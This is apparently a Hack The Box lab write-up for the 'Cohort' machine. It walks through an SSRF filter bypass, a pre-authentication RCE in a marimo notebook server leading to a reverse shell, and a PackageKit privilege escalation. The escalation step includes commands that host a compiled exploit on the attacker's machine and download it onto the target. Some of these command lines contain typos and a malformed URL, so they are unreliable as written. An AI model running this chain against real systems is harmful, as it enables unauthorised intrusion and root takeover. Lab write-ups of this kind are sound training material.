# HTB: Cohort Writeup
## Overview
1. **Target:** Cohort
2. **Difficulty:** Easy
3. **Description:** This machine is a beginner-friendly challenge that introduces users an SSRF vulnerability and two cve exploits. The goal is to gain access to the target machine and retrieve the user and root flags.
4. **Walkthrough:** The walkthrough for this machine can be found [here](https://app.hackthebox.com/machines/Cohort).
## Enumeration
### Nmap Scan
![Nmap Scan](images/portEnum.png)
we found 3 open ports:
- 22/tcp (SSH)
- 80/tcp (HTTP)
- 443/tcp (HTTPS)
so we added the target to our /etc/hosts file and started enumerating the web server.
the HTTP port redirects to the HTTPS port, so we will focus on the HTTPS port.
### Web Enumeration
while enumerating the web service, we found this page:
![image](./images/SSRF.png)
when i found this page, i though it might be vulnerable to SSRF but it  doesnt accept internal IPs, so i tried to bypass it by using other forms of internal IPs like http://0/ and  it worked,so we
using gobuster to enumerate the web service  we found an endpoit called /status but it was not accessible so we tried to access it using the SSRF vulnerability and bingo we got critical information from it:
![image](./images/BypassLoopBack.png)
there was another vhost called "nb-1be3782a8afd3ad5.cohort.htb" that runs on "127.0.0.1:8888"
so we tried to access it and we found a login page and the technology used was "marimo" which is a python notebook so we triied to identify the version of it because it might lead us to cve exploits and we while trying to do it we found the version using the SSRF vulnerability :
![image](./images/MarimoVersion.png)    
while investigating about that version we found that it was affected by CVE-2026-39987, a pre authentication remote code execution(RCE) vulnerability, the root cause of the vulnerability is the /terminal/ws Websocket endpoint that lacks authentication validation
so we tried exploiting it using this script:
[exploit.py](scripts/exploit.py)
and we got this 
![image](./images/exploit.png)
so we used that access token to get into the marimo dashboard from there we had the opportunity to execute a script to get the reverse shell and bingo it worked then we got the user flag:
![image](./images/revshell.png)
the machine runs on ubuntu 24.04 with packagekit 1.2.8-2ubuntu1.2 deliberately pinned via apt-mark hold :this version is vulnerable to CVE-2026-41651 (Pack2TheRoot) so we used this exploit to get the root acccess and the flag:
[cve.c](scripts/cve.c)
this was the attack chain for that :
on my  local machine i compiled the cve.c file using:
``` 
gcc cve.c -o cve  $(pkg-config --cflags --libs glib-2.0 gio-2.0)
```
then we hosted it on HTTP Server:
```
python3 -m http.server 9000
```
then we used the reverse shell to download it and compile it on the target machine using:
```
python3 -c "import urllib.request;urlib.request.urlretrieve('http://<your-ip>:/9000/cve','/tmp/cve')"
```
#### REMARK: YOU GET UR IP USING THIS COMMAND:
```
ip a | grep inet
```
then we make it executable and run it to get root access and the flag:
```
cd /tmp
chmod  +x cve
./cve
```
then bingo we got the root access and the flag:
![image](./images/root.png)
